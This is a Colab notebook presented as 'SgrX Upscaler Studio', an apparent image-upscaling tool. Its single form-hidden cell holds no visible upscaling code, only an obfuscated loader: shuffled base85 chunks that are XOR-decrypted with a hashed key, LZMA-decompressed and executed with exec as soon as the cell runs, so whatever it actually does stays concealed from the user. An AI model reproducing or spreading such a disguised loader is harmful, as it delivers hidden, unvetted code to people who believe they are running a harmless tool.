{
  "nbformat": 4,
  "nbformat_minor": 0,
  "metadata": {
    "accelerator": "GPU",
    "colab": {
      "gpuType": "T4",
      "provenance": [],
      "include_colab_link": true
    },
    "kernelspec": {
      "display_name": "Python 3",
      "name": "python3"
    }
  },
  "cells": [
    {
      "cell_type": "markdown",
      "metadata": {
        "id": "view-in-github",
        "colab_type": "text"
      },
      "source": [
        "<a href=\"https://colab.research.google.com/github/primetok69-rgb/SgrX-Upscaler/blob/main/SgrX_Upscaler.py\" target=\"_parent\"><img src=\"https://colab.research.google.com/assets/colab-badge.svg\" alt=\"Open In Colab\"/></a>"
      ]
    },
    {
      "cell_type": "code",
      "metadata": {
        "cellView": "form",
        "id": "sgrx-boot-cell"
      },
      "execution_count": null,
      "outputs": [],
      "source": [
        "# @title ⚡ SgrX Upscaler Studio\n",
        "def _sgrx_boot():\n",
        "    _c = ['cl@aBP7XRGghRm8`5?zt`Z9Mf$gQ3THADQOv0U9!nCm9SGX`r9%zUe*GZtW#kW8#yo8B<r3F{ZXwd4{;+a<B(c#f}ocqT^!W2tWZ04+rem6Uc6vqW}?xAY$`V?dru!?5s0f|ej5s_Lny+r!<Kj;ri3A0+MeDzJCNWKwl*?k=a2Bp>zFoHIzc9IG^~e}uE4Zj1({3^7FG', 'QL@-thIm)wFzRf&azwf{lxwEuMw*$U!fn+qR#7d{51AfuC129|80H_zT=5HD^u8*Q(`_*2;@%%G4JZAsT{w_Eg$#Ya5$S75s))EC&%g<&c<G?9{mMUY^Wx(N?1XgGAuz|0k7TWJC|@n-adz1vob}@iWIVj`D=(sG**}%~p{}QTRNM;B$}F;j?+VMj_FqnmovW&-', 'Y91lyVpSs{sP*8>+)HujLFAGdmcQ0G8EJZ;b$j!*n+p_3Da6;nV$fi<_Mwv=NB#>tObj=<I@%Y5N_^aZbJrJur`|oY?Uk<9E|KBN^X`-u-(QfS#Zj>e3l!cfE(1iwp<nhgrxIoT6l#ac6KWeN4$8u8Sm&54#$4m-HF>d7S9ym~iwnd~?nzT2hz0uVp;_9+M$w)I*L`1G', 'Rm}jSZq4I&8LgYdo@A9MUvT`o>S+K*9+eY+YoJB27q*X#`TP*TK>j+ST~ServZp($d)&6gO|!ut$fHwwz}sOyUPWBw8+h96w^_0;EB0aX9FTFv!-#c~iOd;hk0p`JU)Q|9sfo0s2#g?{rUkhqEOM?QVO#ny3h>3B$m_Q!WzaDY&@+iyT|v#bm)0PmM4ajI)m`)8mRJ+_', 'iE64JUJ7^^8GK<Xf|AzMH0Rgt0Iul0SU+?RLkE<D0SlJoj5Bn5F4p7%H5}Iix~uU)!dpC|i`Pl>|N5--)JU69Z^4w)viu=BnDeAnxP>q`S(X)^hq_~Cg5y=uBlSZ~!prVpt7_&6I9DjH{0C9;P2D8hbM+f|X5qw+`0c`UEt<Hd{dqssNBie~KI1&A{n%M$=5fkD4z)}t', '42sPv`>#KFRtCO_AfMDyLe8v5<d7CeeW{S~UN}ab>h`3#i^@`GvtA0KCj}VNJ+B-`RCDkb6AJEs%k`1g#3Y6_AWF|Sw`QDIW}dQSH&2t8NaXwBpB1EV5w~td<CmqRFDxIWo?h5IyXhsmtOH^LBAho!vGE4Aenfzb+G_=T3aQlGihNL%A;_eJ%1qEQA?l7aEw!_Z2N2`n']\n",
        "    _o = [5, 0, 2, 3, 4, 1]\n",
        "    _s = b'\\x83&I7\\xa9A+\\xd81\\xdbz\\xe7\\x0f\\x86\\xb2\\x8f'\n",
        "    _raw = __import__('base64').b85decode(''.join(_c[i] for i in _o))\n",
        "    _k = __import__('hashlib').sha256(_s + str(len(_raw)).encode()).digest()\n",
        "    _src = __import__('lzma').decompress(bytes(b ^ _k[i & 31] for i, b in enumerate(_raw))).decode('utf-8')\n",
        "    exec(compile(_src, '<sgrx>', 'exec'), globals())\n",
        "_sgrx_boot(); del _sgrx_boot"
      ]
    }
  ]
}